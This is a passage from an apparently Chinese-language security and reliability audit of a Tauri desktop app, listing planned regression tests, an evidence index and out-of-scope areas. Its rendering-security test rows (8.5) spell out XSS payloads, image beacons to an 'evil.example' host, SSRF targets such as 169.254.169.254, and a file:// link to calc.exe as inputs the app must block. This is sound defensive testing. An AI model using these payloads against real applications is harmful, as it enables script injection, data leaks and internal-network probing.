| 6 | `language change does not drop notifications arriving during resubscribe` | 在 `t` 变更的同一 tick 内推送事件，断言事件仍被处理（验证 ref 化 `t` 后的修复） | `src/renderer/components/hooks/test/useIslandNotificationSubscriptions.test.ts` |
| 7 | `progress interval is cleared when the hook unmounts mid-playback` | 播放中卸载 → `vi.getTimerCount() === 0`；推进 5s 不再调用 `updateProgress` | `src/renderer/components/hooks/test/useIslandNowPlayingSyncRuntime.test.ts`（扩展现有） |
| 8 | `lyrics fetch results are discarded after unmount` | 卸载后 resolve 歌词请求，断言 `setSyncedLyrics` 未被调用 | `src/renderer/components/hooks/test/useIslandNowPlayingSyncRuntime.test.ts` |
| 9 | `pending seek never accumulates across rapid commits` | 连续 `commitSeek` 20 次，断言 `pendingSeek` 始终为单值、旧 timer 全部 `clearTimeout` | `src/renderer/components/hooks/test/usePendingSeek.test.ts`（扩展现有） |
| 10 | `cli session start does not leak audio elements` | 触发 N 次会话开始，断言创建的 `Audio` 实例数 ≤ 1（复用单例） | `src/renderer/components/hooks/test/useClaudeCliSessionStatus.test.ts`（扩展现有） |
| 11 | `auto dim interval and listener are released on unmount` | 卸载后 `vi.getTimerCount() === 0`，`island-auto-dim-config-updated` 监听已移除，`--island-opacity` 已还原 | `src/renderer/components/hooks/test/useIslandAutoDim.test.ts`（扩展现有） |
| 12 | `hover polling stops when the hook unmounts mid-await` | `isMouseInWindow` 挂起时卸载，resolve 后不再调度下一次 `setTimeout` | `src/renderer/components/hooks/test/useIslandHoverInteraction.test.ts`（扩展现有） |

### 8.2 形变令牌与动画

| # | 用例名 | 断言目标 | 放置路径 |
|---|---|---|---|
| 13 | `stale transition token still releases the native window` | `begin(A→B)` 后 `begin(B→A)`，再用**旧令牌**调用 `completeIslandWindowTransition(oldId)` → 断言 `window.api.completeWindowTransition` 仍被调用（以最新令牌）或 Rust 侧 pending 被清 | `src/renderer/utils/test/islandWindowTransition.test.ts`（新建） |
| 14 | `active transition id returns to zero after a completed morph` | 完整 begin → complete 流程后 `getIslandWindowTransitionId() === 0` 且 `listeners` 被通知 | `src/renderer/utils/test/islandWindowTransition.test.ts` |
| 15 | `shell morph timers are cancelled on rapid state flips` | 连续 10 次状态反转，断言任意时刻最多 1 个 `setTimeout` + 1 个 `rAF` 存活 | `src/renderer/components/hooks/test/useDynamicIslandShell.test.ts`（扩展现有） |
| 16 | `content transition releases the retained layer when the target returns` | A→B（重）→A，断言不重复等待整段动画且 `retained` 被清空 | `src/renderer/components/components/test/islandContentTransition.test.tsx`（新建） |
| 17 | `content transition cancels pending timer on unmount` | `pending === true` 时卸载 → `vi.getTimerCount() === 0` | `src/renderer/components/components/test/islandContentTransition.test.tsx` |

### 8.3 Zustand 一致性与持久化

| # | 用例名 | 断言目标 | 放置路径 |
| 18 | `handleNowPlayingUpdate(null) clears lyrics state atomically` | 单次调用后 `syncedLyrics === null && lyricsLoading === false && translationLyrics === null` | `src/renderer/store/slices/test/mediaSlice.test.ts`（扩展现有） |
| 19 | `pomodoro running blocks lyrics and video takeover` | `pomodoroRunning = true` + `isPlaying = true` → 断言状态保持 `idle`（修复后） | `src/renderer/components/hooks/test/useIslandStateBridges.test.ts`（扩展现有） |
| 20 | `corrupted chat recovery journal does not permanently break the chat` | 写入非法 JSON 到 `eIsland_aiChatRecovery`，`ensureAiChatReady()` 应清掉该键并成功就绪（而非永久 `aiChatStorageError`） | `src/renderer/store/slices/test/aiChatPersistence.test.ts`（扩展现有） |
| 21 | `ai config save failure surfaces an error instead of silently dropping` | `localStorage.setItem` 抛 `QuotaExceededError` → 断言有可见错误标记 | `src/renderer/store/slices/test/aiSlice.test.ts`（扩展现有） |
| 22 | `ai chat storage is bounded by session and message caps` | 写入超限会话后 `list()` 返回条数 ≤ 上限 | `src/renderer/store/utils/test/aiChatStorageRuntime.test.ts`（扩展现有） |
| 23 | `weather storage read failure falls back to defaults without throwing` | `localStorage.getItem` 抛异常 → 返回默认 `WeatherData` | `src/renderer/store/utils/test/storage.test.ts`（扩展现有） |
| 24 | `store exposes exactly one notification field source` | 断言合并后的 store 中 `notification` 不由两个 slice 重复提供（删除死 slice 后） | `src/renderer/store/slices/test/index.test.ts`（扩展现有） |

### 8.4 上岛优先级与竞态

| # | 用例名 | 断言目标 | 放置路径 |
|---|---|---|---|
| 25 | `music wins when music and video start in the same commit` | 同一次渲染中 `isPlaying=true` + `videoInfo` 非空 → 最终 `state === 'lyrics'` | `src/renderer/components/hooks/test/useIslandStateBridges.test.ts` |
| 26 | `music preempts video while the UI state is locked` | `uiStateLocked=true` + `state='video'` + `isPlaying=true` → 断言退出 video（修复后） | `src/renderer/components/hooks/test/useIslandStateBridges.test.ts` |
| 27 | `video leaves the island when the timer starts` | `state='video'` + `timerState='running'` → 断言回落 idle（修复后） | `src/renderer/components/hooks/test/useIslandStateBridges.test.ts` |
| 28 | `trae bridge does not collapse the island while another provider is active` | `cliProvider='trae'` + Trae `active=false` + Claude 会话活跃 → 断言不调用 `setIdle` | `src/renderer/components/hooks/test/useTraeIslandBridge.test.ts`（扩展现有） |
| 29 | `dsh collapse debounce does not steal a trae cli state` | DSH 5s 定时器触发时 `cliProvider='trae'` → 断言不 `setIdle`（现有行为，回归保护） | `src/renderer/components/hooks/test/useClaudeCliSessionStatus.test.ts` |
| 30 | `hover leave target falls back to cli when only claude is active` | Trae `active=false`、Claude 活跃 → `resolveHoverLeaveTarget(...) === 'cli'` | `src/renderer/components/hooks/test/hoverLeaveTarget.test.ts`（新建） |
| 31 | `hover leave target respects pomodoro running` | `pomodoroRunning=true` + 音乐播放中 → 返回 `'idle'`（修复后） | `src/renderer/components/hooks/test/hoverLeaveTarget.test.ts` |

### 8.5 渲染安全

| # | 用例名 | 断言目标 | 放置路径 |
|---|---|---|---|
| 32 | `assistant markdown strips javascript: links` | 输入 `[x](javascript:alert(1))` → 渲染出的 `<a>` 无 `href` 或 `href === ''` | `src/renderer/components/states/maxExpand/components/agent/components/test/assistantMarkdown.test.tsx`（扩展现有） |
| 33 | `assistant markdown escapes raw html` | 输入 `<img src=x onerror=alert(1)>` → 不产生 `<img>` 元素 | 同上 |
| 34 | `assistant markdown blocks remote image beacons` | 输入 `![](https://evil.example/p.png)` → 断言被 `disallowedElements` 移除（修复后） | 同上 |
| 35 | `site link does not fetch private network hosts` | `href='http://127.0.0.1:8080/'`、`http://192.168.1.1/`、`http://169.254.169.254/` → 断言 `netFetch` 未被调用 | `src/renderer/components/states/maxExpand/components/agent/components/test/markdownSiteLink.test.tsx`（新建） |
| 36 | `site link meta cache is bounded` | 渲染 500 个不同链接 → `SITE_LINK_META_CACHE.size <= CAP` | 同上 |
| 37 | `announcement body sanitizer strips style, form and event attributes` | 输入含 `<style>`、`<form>`、`onclick`、`style="…"` 的 HTML → 断言均被移除（白名单修复后） | `src/renderer/components/states/announcement/components/test/announcementBody.test.tsx`（扩展现有） |
| 38 | `announcement body only opens http(s) links externally` | 注入 `<a href="file:///C:/Windows/System32/calc.exe">` → 断言 `clipboardOpenUrl` 未被调用或被 Rust 拒绝 | 同上 |
| 39 | `katex rendering blocks href and url commands` | 输入 `\href{javascript:alert(1)}{x}`、`\url{javascript:…}` → 输出不含 `<a>` 且无 `javascript:` | `src/renderer/components/states/maxExpand/components/calculator/components/test/formulaExpression.test.tsx`（新建或扩展） |
| 40 | `katex anchor ids cannot escape htmlData` | 构造极端 `FormulaDocument`（超长文本、特殊字符）→ 渲染 HTML 中 `data-formula-anchor` 均为数字 | `src/renderer/components/states/maxExpand/components/calculator/utils/test/formulaKatexCompiler.test.ts`（扩展现有） |
| 41 | `cli event summary does not render remote images` | `event.summary = '![](https://evil/x.png)'` → 断言无 `<img>` | `src/renderer/components/states/maxExpand/components/cli/components/test/eventRow.test.tsx`（扩展现有） |
| 42 | `i18n interpolation is escaped when rendered as text` | `t('key', { name: '<img src=x onerror=1>' })` → 渲染结果不含 `<img>` 元素 | `src/renderer/i18n/test/i18nRuntime.test.tsx`（新建） |

### 8.6 性能与 i18n

| # | 用例名 | 断言目标 | 放置路径 |
|---|---|---|---|
| 43 | `main island selector does not re-render on progress ticks` | `updateProgress` 连续 100 次 → `DynamicIsland` 渲染次数 ≤ 1 | `src/renderer/components/test/dynamicIsland.test.ts`（扩展现有） |
| 44 | `hover polling interval is paused while the document is hidden` | `document.hidden = true` → 不再调用 `isMouseInWindow`（修复后） | `src/renderer/components/hooks/test/useIslandHoverInteraction.test.ts` |
| 45 | `empty translation values fall back to the key or default language` | locale 中某键为 `""` → `t(key)` 不返回空串（若采纳建议） | `src/renderer/i18n/test/i18nRuntime.test.tsx` |
| 46 | `long english and japanese labels are truncated in the capsule` | 渲染 500×42 的 lyrics / cli / video 胶囊，注入 120 字符英文标题 → 断言 `scrollWidth > clientWidth` 时存在 `text-overflow: ellipsis` 或 marquee 类 | `src/renderer/components/states/test/capsuleOverflow.test.tsx`（新建，jsdom 下可用 `getComputedStyle` 断言） |
| 47 | `notification action row does not overflow in en-US / ja-JP` | 断言 `.notification-actions` 的 `scrollWidth <= clientWidth` 或已启用 `flex-wrap` | `src/renderer/components/states/notification/test/notificationContentRuntime.test.tsx`（扩展现有） |

---

## 附录 A：关键证据索引

| 主题 | 文件:行 |
|---|---|
| IPC 订阅底座（on/off/分发） | `src/tauri/runtime.ts:54-58, 171-186` |
| API 层退订包装 | `src/tauri/api.ts:1346-1354, 1722-1730, 1784-1792, 1804-1812, 1832-1840` |
| 通知订阅（7 个 effect） | `src/renderer/components/hooks/useIslandNotificationSubscriptions.ts:93-249` |
| 通知写入（无队列） | `src/renderer/store/slices/notificationSlice.ts:31-39`、`src/renderer/store/slices/islandSlice.ts:261-267` |
| 通知音效（每次 2 次 IPC） | `src/renderer/utils/audio/notificationSound.ts:48-77` |
| 未清理的 snooze 定时器 | `src/renderer/components/states/notification/NotificationContent.tsx:264` |
| NowPlaying 清理 | `src/renderer/components/hooks/useIslandNowPlayingSync.ts:542-555` |
| PendingSeek 单值 + 清理 | `src/renderer/components/hooks/usePendingSeek.ts:76-100` |
| 外壳形变定时器 | `src/renderer/components/hooks/useDynamicIslandShell.ts:141-167` |
| 内容过渡定时器 | `src/renderer/components/components/islandContentTransition.tsx:106-124` |
| 形变令牌 | `src/renderer/utils/islandWindowTransition.ts:26-92` |
| Rust 过渡命令 | `src-tauri/src/commands/window.rs:100-125` |
| Rust 收缩 watchdog | `src-tauri/src/features/windowing/layout.rs:437-537` |
| GSAP 唯一使用点 | `src/renderer/components/states/maxExpand/components/cli/components/EventRow.tsx:57-65` |
| Store 合并顺序 | `src/renderer/store/slices/index.ts:37-45` |
| AI 配置持久化 | `src/renderer/store/slices/aiSlice.ts:39-110, 503-520, 535-583` |
| AI 聊天 IndexedDB | `src/renderer/store/utils/aiChatStorage.ts:29-156` |
| 天气/网络持久化 | `src/renderer/store/utils/storage.ts:139-356` |
| 上岛优先级 | `src/renderer/components/hooks/useIslandStateBridges.ts:85-182` |
| Trae 桥接 | `src/renderer/components/hooks/useTraeIslandBridge.ts:61-97` |
| CLI 状态（DSH 5s 防抖） | `src/renderer/components/hooks/useClaudeCliSessionStatus.ts:92-245` |
| 回落目标判定 | `src/renderer/components/hooks/hoverLeaveTarget.ts:43-64` |
| Markdown（Agent） | `src/renderer/components/states/maxExpand/components/agent/components/AssistantMarkdown.tsx:34-66` |
| Markdown（CLI） | `src/renderer/components/states/maxExpand/components/cli/components/EventRow.tsx:50` |
| react-markdown 默认 urlTransform | `node_modules/react-markdown/lib/index.js:124, 320, 421` |
| 站点链接 + 标题抓取 | `src/renderer/components/states/maxExpand/components/agent/components/MarkdownSiteLink.tsx:40-166`、`src/renderer/api/site/siteMetaApi.ts:226-240` |
| 公告净化 | `src/renderer/components/states/announcement/components/AnnouncementBody.tsx:62-79`、`.../hooks/useAnnouncementToc.ts:33-41` |
| KaTeX trust 配置 | `src/renderer/components/states/maxExpand/components/calculator/components/FormulaExpression.tsx:39-46`、`.../HistoryMath.tsx:36-43` |
| KaTeX 锚点生成 | `src/renderer/components/states/maxExpand/components/calculator/utils/formulaKatexCompiler.ts:195-205` |
| CSP 关闭 | `src-tauri/tauri.conf.json:15-17` |
| 外链打开校验 | `src-tauri/src/commands/lifecycle.rs:94-103` |
| i18n 配置 | `src/renderer/i18n/index.ts:104-138` |
| 主选择器（useShallow） | `src/renderer/components/utils/selectDynamicIslandState.ts:27-68`、`src/renderer/components/DynamicIsland.tsx:49` |
| 列表上限 | `.../clipBoardHistory/hooks/useClipboardHistoryItems.ts:74-76`、`.../localFileSearch/hooks/useLocalFileSearch.ts:42,124` |
| 截断 CSS | `src/renderer/styles/lyrics/lyrics.css:77-140`、`styles/video/video-state.css:65-89`、`styles/cli/cli-state.css:105-250` |
| 死依赖 tesseract.js | `package.json:107` |

## 附录 B：本次审计未覆盖的范围

- `src/renderer/components/states/**` 中除 notification / cli / video / lyrics / maxExpand(agent, calculator, announcement, stock, clipBoardHistory, localFileSearch, todo, album) 之外的子模块（games、miniGame、mail、calendar、worldClock、toolbox、tools、urlFavorites、memo、setting、app）仅做依赖/危险 API 扫描，未做逐 hook 清理核对。
- 独立窗口（`useStandaloneWindow*` 系列 hook）与 `states/guide`、`states/expand` 的完整清理核对。
- `web/`（文档站）与 `cli/`（开发 CLI）。
- Rust 侧除 `commands/window.rs`、`commands/lifecycle.rs`、`features/windowing/layout.rs` 之外的实现。
- 运行时验证（未启动应用、未跑 E2E）：所有"疑似缺陷"需在真实 Windows 环境下复现确认。
